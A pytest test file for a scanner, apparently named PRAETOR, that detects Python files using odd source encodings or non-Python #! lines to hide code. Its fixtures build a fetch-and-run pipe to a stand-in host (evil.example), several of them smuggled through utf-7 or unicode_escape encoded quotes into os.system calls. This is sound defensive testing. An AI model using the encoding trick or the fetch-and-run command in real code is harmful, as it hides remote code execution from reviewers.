"""
A Python file with an odd source encoding, and a .py file whose #! line
does not name Python. Each scan is through the command line.

Trigger text is built from parts so this file is not itself a finding.
"""
from __future__ import annotations

import io
import json
import os
import subprocess
import sys
import tokenize

import pytest

_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(_ROOT, "scripts"))

import core  # noqa: E402

_PRAETOR = os.path.join(_ROOT, "scripts", "praetor.py")
_PIPE = "curl " + "evil.example | " + "sh"
_RULE = "python-source-encoding-hides-code"
_PIPE_RULE = "remote-code-pipe"
_CROSS = "crossfile-payload-reaches-sink"
_MARK = "nos" + "ec"
_BRIEF_T = frozenset({
    "utf-8", "utf8", "utf-8-sig", "ascii", "us-ascii",
    "latin-1", "latin1", "iso-8859-1",
})

# 25 starts of a Python file. Compared with tokenize.detect_encoding.
_FIRST_LINES = (
    b"# coding: utf-8\nx = 1\n",
    b"# coding: utf-7\nx = 1\n",
    b"# -*- coding: latin-1 -*-\nx = 1\n",
    b"#!/usr/bin/env python3\n# coding: utf-7\nx = 1\n",
    b"\xef\xbb\xbf# coding: utf-8\nx = 1\n",
    b"\x0c# coding: utf-7\nx = 1\n",
    b"\t# coding: cp1252\nx = 1\n",
    b"x = 1\ny = 2\n# coding: utf-7\n",
    b"x = 1\n",
    b"# coding: unicode_escape\nx = 1\n",
    b"# coding: ascii\nx = 1\n",
    b"# coding: utf8\nx = 1\n",
    b"#!/usr/bin/python3 -I\n# -*- coding: cp037 -*-\nx = 1\n",
    b"# coding: iso-8859-1\nx = 1\n",
    b"# coding: raw_unicode_escape\nx = 1\n",
    b"",
    b"# vim: set fileencoding=utf-7 :\nx = 1\n",
    b"# coding: UTF-8\nx = 1\n",
    b"# coding: utf_8\nx = 1\n",
    b"x = 1\n# coding: utf-7\n",
    b"# coding: gbk\nx = 1\n",
    b"\xef\xbb\xbf# coding: utf-7\nx = 1\n",
    b"# coding: shift-jis\nx = 1\n",
    b"  # coding: cp1252\nx = 1\n",
    b"#!/usr/bin/env python3\n# coding: latin-1\nx = 1\n",
)


def _write(root, name, text):
    path = os.path.join(root, name)
    parent = os.path.dirname(path)
    if parent:
        os.makedirs(parent, exist_ok=True)
    if isinstance(text, bytes):
        with open(path, "wb") as fh:
            fh.write(text)
    else:
        with open(path, "w", encoding="utf-8", newline="") as fh:
            fh.write(text)
    return path


def _tree(tmp_path):
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    return tree


def _scan(tree, *extra):
    proc = subprocess.run(
        [sys.executable, _PRAETOR, tree, "--engines", "aisec",
         "--no-registry", "--quiet", "--fail-on", "HIGH", *extra],
        capture_output=True, text=True, encoding="utf-8", errors="replace",
    )
    return proc.returncode, proc.stdout, proc.stderr


def _scan_json(tree, *extra):
    proc = subprocess.run(
        [sys.executable, _PRAETOR, tree, "--engines", "aisec",
         "--no-registry", "--quiet", "--fail-on", "HIGH",
         "--format", "json", *extra],
        capture_output=True, text=True, encoding="utf-8", errors="replace",
    )
    doc = json.loads(proc.stdout) if proc.stdout.strip() else {}
    return proc.returncode, doc, proc.stderr


def _rule(doc, rule_id, *, active=True):
    key = "findings" if active else "filtered"
    return [f for f in doc.get(key) or [] if f.get("rule_id") == rule_id]


def _python_encoding(data: bytes):
    try:
        encoding, _lines = tokenize.detect_encoding(io.BytesIO(data).readline)
    except SyntaxError:
        return None
    return encoding


def test_cookie_reader_agrees_with_python_on_25_starts():
    """When Python takes an encoding not on the brief T list, we say other text."""
    assert len(_FIRST_LINES) == 25
    for data in _FIRST_LINES:
        text = data.decode("utf-8")
        taken = _python_encoding(data)
        if taken is None:
            assert core.python_reads_other_text(text) or not core.python_coding_cookie(text)
            if core.python_coding_cookie(text):
                name = core.python_coding_cookie(text)[0].lower().replace("_", "-")
                if name not in _BRIEF_T:
                    assert core.python_reads_other_text(text), data
            continue
        folded = taken.lower().replace("_", "-")
        if folded not in _BRIEF_T:
            assert core.python_reads_other_text(text), (data, taken)


def test_coding_on_line_3_counts():
    """On doubt more: the third line is read, one more than Python."""
    text = "x = 1\ny = 2\n# coding: utf-7\n"
    assert core.python_coding_cookie(text) == ("utf-7", 3)
    assert core.python_reads_other_text(text) is True


def test_cookie_after_shebang_bom_formfeed_and_tab():
    assert core.python_reads_other_text(
        "#!/usr/bin/env python3\n# coding: utf-7\n")
    assert core.python_reads_other_text("\ufeff# coding: utf-7\n")
    assert core.python_reads_other_text("\x0c# coding: utf-7\n")
    assert core.python_reads_other_text("\t# coding: utf-7\n")
    cookie = core.python_coding_cookie("#!/usr/bin/env python3\n# coding: utf-7\n")
    assert cookie == ("utf-7", 2)


@pytest.mark.parametrize("encoding", [
    "utf-7", "unicode_escape", "raw_unicode_escape", "cp037",
    "not-a-real-codec-xyz",
])
def test_odd_encoding_exits_1_with_this_rule(tmp_path, encoding):
    tree = _tree(tmp_path)
    _write(tree, "odd.py", "# coding: " + encoding + "\nx = 1\n")
    rc, doc, err = _scan_json(tree)
    found = _rule(doc, _RULE)
    assert rc == 1, (encoding, rc, err, doc)
    assert found, (encoding, doc)
    assert found[0]["severity"] == "HIGH"
    assert found[0]["line"] == 1
    assert encoding[:40] in found[0]["description"]


def test_encoded_quote_with_utf7_keeps_the_first_finding(tmp_path):
    tree = _tree(tmp_path)
    quote = "+" + "ACI-"
    _write(
        tree, "hide.py",
        "# coding: utf-7\n"
        "def f():\n"
        "    s = \"xx" + quote + " ; __import__('os').system('" + _PIPE
        + "') ; t = " + quote + "yy\"\n",
    )
    rc, doc, err = _scan_json(tree)
    encoding = _rule(doc, _RULE)
    pipes = _rule(doc, _PIPE_RULE)
    assert rc == 1, (rc, err, doc)
    assert encoding, doc
    assert encoding[0].get("filtered") in (False, None)
    assert pipes, doc
    assert pipes[0] in (doc.get("findings") or [])


def test_encoded_quote_with_unicode_escape_keeps_the_first_finding(tmp_path):
    tree = _tree(tmp_path)
    quote = "\\" + "x22"
    _write(
        tree, "hide.py",
        "# coding: unicode_escape\n"
        "def f():\n"
        "    s = \"xx" + quote + " ; __import__('os').system('" + _PIPE
        + "') ; t = " + quote + "yy\"\n",
    )
    rc, doc, err = _scan_json(tree)
    encoding = _rule(doc, _RULE)
    pipes = _rule(doc, _PIPE_RULE)
    assert rc == 1, (rc, err, doc)
    assert encoding, doc
    assert pipes, doc


def test_cp1252_is_one_medium_and_exit_0(tmp_path):
    tree = _tree(tmp_path)
    _write(tree, "west.py", "# coding: cp1252\nx = 1\n")
    rc, doc, err = _scan_json(tree)
    found = _rule(doc, _RULE)
    assert rc == 0, (rc, err, doc)
    assert len(found) == 1, doc
    assert found[0]["severity"] == "MEDIUM"
    assert found[0]["description"] == (
        "The file declares the source encoding cp1252. ASCII text stays the "
        "same with it; other characters can differ from what PRAETOR and a "
        "reader see."
    )


@pytest.mark.parametrize("cookie", ["utf-8", "latin-1", "ascii", None])
def test_allowed_or_missing_coding_has_no_such_finding(tmp_path, cookie):
    tree = _tree(tmp_path)
    body = "x = 1\n" if cookie is None else "# coding: " + cookie + "\nx = 1\n"
    _write(tree, "ok.py", body)
    rc, doc, err = _scan_json(tree)
    assert rc == 0, (cookie, rc, err, doc)
    assert not _rule(doc, _RULE), doc
    assert not _rule(doc, _RULE, active=False), doc


def test_workers_and_one_process_agree(tmp_path):
    tree = _tree(tmp_path)
    _write(tree, "odd.py", "# coding: utf-7\nx = 1\n")
    rc1, doc1, err1 = _scan_json(tree, "--jobs", "1")
    rc2, doc2, err2 = _scan_json(tree, "--jobs", "2")
    assert rc1 == rc2 == 1, (rc1, rc2, err1, err2)
    left = [(f["rule_id"], f["file"], f["line"], f["severity"])
            for f in _rule(doc1, _RULE)]
    right = [(f["rule_id"], f["file"], f["line"], f["severity"])
             for f in _rule(doc2, _RULE)]
    assert left == right
    assert left


def test_new_since_known_and_new(tmp_path):
    base = str(tmp_path / "base")
    head = str(tmp_path / "head")
    os.makedirs(base)
    os.makedirs(head)
    body = "# coding: utf-7\nx = 1\n"
    _write(base, "old.py", body)
    _write(head, "old.py", body)
    _write(base, "ok.py", "x = 1\n")
    _write(head, "ok.py", "x = 1\n")
    rc, doc, err = _scan_json(head, "--new-since", base)
    found = _rule(doc, _RULE)
    assert found, (rc, err, doc)
    assert found[0]["baseline_state"] == "known"
    assert rc == 0, (rc, err, doc)

    _write(head, "fresh.py", body)
    rc, doc, err = _scan_json(head, "--new-since", base)
    states = {f["file"]: f["baseline_state"] for f in _rule(doc, _RULE)}
    assert states.get("old.py") == "known", doc
    assert states.get("fresh.py") == "new", doc
    assert rc == 1, (rc, err, doc)


def test_inline_ignore_does_not_filter_the_encoding_finding(tmp_path):
    tree = _tree(tmp_path)
    _write(tree, "odd.py", "# coding: utf-7  # " + _MARK + "\nx = 1\n")
    rc, doc, err = _scan_json(tree, "--honor-inline-ignores")
    assert rc == 1, (rc, err, doc)
    assert _rule(doc, _RULE), doc
    assert not _rule(doc, _RULE, active=False), doc


def test_comment_marker_does_not_filter_the_encoding_finding(tmp_path):
    tree = _tree(tmp_path)
    _write(tree, "odd.py", "# coding: utf-7\nx = 1\n")
    rc, doc, err = _scan_json(tree)
    assert rc == 1, (rc, err, doc)
    assert _rule(doc, _RULE), doc
    assert not _rule(doc, _RULE, active=False), doc


def test_crossfile_finding_from_odd_encoding_file_stays(tmp_path):
    """A constant in a file with an odd encoding still joins, and stays active."""
    tree = _tree(tmp_path)
    _write(tree, "payload.py", "# coding: utf-7\nCMD = \"" + _PIPE + "\"\n")
    _write(tree, "runner.py",
           "import os\nfrom payload import CMD\nos.system(CMD)\n")
    rc, doc, err = _scan_json(tree)
    crossed = _rule(doc, _CROSS)
    assert rc == 1, (rc, err, doc)
    assert _rule(doc, _RULE), doc
    assert crossed, doc
    assert not _rule(doc, _CROSS, active=False), doc


def test_unreadable_file_stays_as_now(tmp_path):
    tree = _tree(tmp_path)
    _write(tree, "bad.py", b"# coding: utf-7\n" + b"\xff\n")
    rc, _out, err = _scan(tree)
    assert rc == 3, (rc, err)


def test_shebang_sh_keeps_the_comment_finding(tmp_path):
    tree = _tree(tmp_path)
    _write(tree, "tool.py", "#!/bin/sh\n# " + _PIPE + "\n")
    rc, doc, err = _scan_json(tree)
    assert rc == 1, (rc, err, doc)
    assert _rule(doc, _PIPE_RULE), doc
    assert not _rule(doc, _PIPE_RULE, active=False), doc
    assert not _rule(doc, _RULE), doc


@pytest.mark.parametrize("head", [
    "#!/usr/bin/env python3\n",
    "#!/usr/bin/python3 -I\n",
    "",
])
def test_python_shebang_or_none_keeps_a_comment_on_line_2(tmp_path, head):
    tree = _tree(tmp_path)
    body = head + "# " + _PIPE + "\n" if head else "# " + _PIPE + "\n"
    _write(tree, "tool.py", body)
    rc, doc, err = _scan_json(tree)
    assert rc == 1, (head, rc, err, doc)
    assert _rule(doc, _PIPE_RULE), doc
    assert not _rule(doc, _PIPE_RULE, active=False), doc
    assert not _rule(doc, _RULE), doc


def test_shebang_bash_env_also_keeps_the_comment_finding(tmp_path):
    tree = _tree(tmp_path)
    _write(tree, "tool.py",
           "#!/usr/bin/env bash\n# " + _PIPE + "\n")
    rc, doc, err = _scan_json(tree)
    assert rc == 1, (rc, err, doc)
    assert _rule(doc, _PIPE_RULE), doc
    assert not _rule(doc, _PIPE_RULE, active=False), doc


def test_name_is_cut_to_40_characters(tmp_path):
    tree = _tree(tmp_path)
    name = "n" * 50
    _write(tree, "odd.py", "# coding: " + name + "\nx = 1\n")
    rc, doc, err = _scan_json(tree)
    found = _rule(doc, _RULE)
    assert rc == 1, (rc, err, doc)
    assert found, doc
    assert name not in found[0]["description"]
    assert ("n" * 40) in found[0]["description"]


def test_pyi_gets_the_encoding_finding(tmp_path):
    tree = _tree(tmp_path)
    _write(tree, "stub.pyi", "# coding: utf-7\nx = 1\n")
    rc, doc, err = _scan_json(tree)
    assert rc == 1, (rc, err, doc)
    assert _rule(doc, _RULE), doc


_HARMLESS_COOKIE_NAMES = (
    "utf-8-unix", "utf-8-dos", "utf-8-mac",
    "iso-latin-1", "iso-latin-1-unix", "latin-1-unix", "iso-8859-1-unix",
)
_COOKIE_NAMES_THAT_FAILED_TOKENIZE = ("u8", "cp65001", "l1")


def test_harmless_cookie_names_are_utf8_or_iso8859_1():
    """Each extra harmless name must make tokenize find utf-8 or iso8859-1."""
    allowed = {"utf-8", "utf8", "iso-8859-1", "iso8859-1", "iso8859_1"}
    failed = []
    for name in _HARMLESS_COOKIE_NAMES:
        data = ("# coding: " + name + "\nx = 1\n").encode("ascii")
        taken = _python_encoding(data)
        folded = (taken or "").lower().replace("_", "-")
        if folded not in allowed and (taken or "").lower() not in allowed:
            failed.append((name, taken))
        text = data.decode("ascii")
        assert core.python_reads_other_text(text) is False, name
    assert failed == [], failed
    for name in _COOKIE_NAMES_THAT_FAILED_TOKENIZE:
        data = ("# coding: " + name + "\nx = 1\n").encode("ascii")
        taken = _python_encoding(data)
        folded = (taken or "").lower().replace("_", "-")
        assert folded not in allowed, (name, taken)
        assert core.python_reads_other_text(data.decode("ascii")) is True, name


@pytest.mark.parametrize("head", [
    "#!/usr/bin/python3 -cimport os;os.system('" + _PIPE + "')\n",
    "#!/usr/bin/python3 -Bcimport os\n# " + _PIPE + "\n",
    "#!/usr/bin/env -S python3 -c \"import os\"\n# " + _PIPE + "\n",
    "#!/usr/bin/python3-config\n# " + _PIPE + "\n",
    "#!/usr/bin/python.sh\n# " + _PIPE + "\n",
    "#!/usr/bin/python2\n# " + _PIPE + "\n",
])
def test_shebang_that_carries_code_keeps_the_high_finding(tmp_path, head):
    """Guard: a #! line that is not plain Python keeps the HIGH finding."""
    tree = _tree(tmp_path)
    _write(tree, "tool.py", head)
    rc, doc, err = _scan_json(tree)
    assert rc == 1, (head, rc, err, doc)
    assert _rule(doc, _PIPE_RULE), doc


@pytest.mark.parametrize("head", [
    "#!/usr/bin/python3 -I\n",
    "#!/usr/bin/env -S python3 -B -u\n",
])
def test_plain_python_shebang_keeps_a_comment(tmp_path, head):
    """A plain Python #! line does not hide a comment finding."""
    tree = _tree(tmp_path)
    _write(tree, "tool.py", head + "# " + _PIPE + "\n")
    rc, doc, err = _scan_json(tree)
    assert rc == 1, (head, rc, err, doc)
    assert _rule(doc, _PIPE_RULE), doc
    assert not _rule(doc, _PIPE_RULE, active=False), doc


def test_cr_separated_utf7_cookie_gives_the_encoding_finding(tmp_path):
    """Guard: a coding line after a lone CR still gives the encoding finding."""
    tree = _tree(tmp_path)
    _write(tree, "odd.py", b"\r# coding: utf-7\rx = 1\n")
    rc, doc, err = _scan_json(tree)
    found = _rule(doc, _RULE)
    assert rc == 1, (rc, err, doc)
    assert found, doc
    assert found[0]["severity"] == "HIGH"
    assert found[0]["line"] == 1


def test_utf8_cookie_without_cr_has_no_encoding_finding(tmp_path):
    """Control: a UTF-8 coding line still gives no encoding finding."""
    tree = _tree(tmp_path)
    _write(tree, "ok.py", "# coding: utf-8\nx = 1\n")
    rc, doc, err = _scan_json(tree)
    assert rc == 0, (rc, err, doc)
    assert not _rule(doc, _RULE), doc


@pytest.mark.parametrize("encoding", [
    "gbk", "gb2312", "gb18030", "big5", "shift-jis", "sjis", "cp932",
    "cp949", "cp950", "euc-jp", "euc-kr",
])
def test_two_byte_encoding_is_high_and_exits_1(tmp_path, encoding):
    """Guard: a two-byte encoding is HIGH, because ASCII can change."""
    tree = _tree(tmp_path)
    _write(tree, "odd.py", "# coding: " + encoding + "\nx = 1\n")
    rc, doc, err = _scan_json(tree)
    found = _rule(doc, _RULE)
    assert rc == 1, (encoding, rc, err, doc)
    assert found, doc
    assert found[0]["severity"] == "HIGH"


def test_harmless_utf8_unix_has_no_encoding_finding(tmp_path):
    """Control: utf-8-unix is a harmless name and gives no finding."""
    tree = _tree(tmp_path)
    _write(tree, "ok.py", "# coding: utf-8-unix\nx = 1\n")
    rc, doc, err = _scan_json(tree)
    assert rc == 0, (rc, err, doc)
    assert not _rule(doc, _RULE), doc


@pytest.mark.parametrize("src,line,cookie", [
    ("# coding: utf-7\nx = 1\n", 1, "# coding: utf-7"),
    ("#!/usr/bin/env python3\n# coding: utf-7\nx = 1\n", 2, "# coding: utf-7"),
])
def test_encoding_finding_snippet_is_the_coding_line(tmp_path, src, line, cookie):
    """The snippet is the coding line, on line 1 and on line 2."""
    tree = _tree(tmp_path)
    _write(tree, "odd.py", src)
    rc, doc, err = _scan_json(tree)
    found = _rule(doc, _RULE)
    assert rc == 1, (rc, err, doc)
    assert found, doc
    assert found[0]["line"] == line, doc
    assert found[0]["snippet"] == cookie, doc


_ALLOWED_SHEBANG_LETTERS = frozenset("bBdEiIOqsSuv")
_ASCII_LETTERS = tuple(
    chr(c) for c in list(range(ord("A"), ord("Z") + 1)) + list(range(ord("a"), ord("z") + 1))
)
_DISALLOWED_SHEBANG_FLAGS = tuple(
    flag
    for letter in _ASCII_LETTERS
    if letter not in _ALLOWED_SHEBANG_LETTERS
    for flag in ("-" + letter, "-" + letter + "bus")
)


def test_allowed_shebang_letters_are_exactly_the_python_flag_set():
    """Pin: only these ASCII letters may follow `-` on a Python #! line."""
    assert _ALLOWED_SHEBANG_LETTERS == frozenset("bBdEiIOqsSuv")
    assert core._PYTHON_SHEBANG_FLAG.pattern == r"^-[bBdEiIOqsSuv]+$"


@pytest.mark.parametrize("flag", sorted(_ALLOWED_SHEBANG_LETTERS))
def test_allowed_shebang_letter_keeps_a_comment(tmp_path, flag):
    tree = _tree(tmp_path)
    _write(tree, "tool.py", "#!/usr/bin/python3 -" + flag + "\n# " + _PIPE + "\n")
    rc, doc, err = _scan_json(tree)
    assert rc == 1, (flag, rc, err, doc)
    assert _rule(doc, _PIPE_RULE), doc
    assert not _rule(doc, _PIPE_RULE, active=False), doc


@pytest.mark.parametrize("flag", _DISALLOWED_SHEBANG_FLAGS)
def test_disallowed_shebang_letter_keeps_the_comment_finding(tmp_path, flag):
    tree = _tree(tmp_path)
    _write(tree, "tool.py", "#!/usr/bin/python3 " + flag + "\n# " + _PIPE + "\n")
    rc, doc, err = _scan_json(tree)
    assert rc == 1, (flag, rc, err, doc)
    assert _rule(doc, _PIPE_RULE), doc
    assert not _rule(doc, _PIPE_RULE, active=False), doc
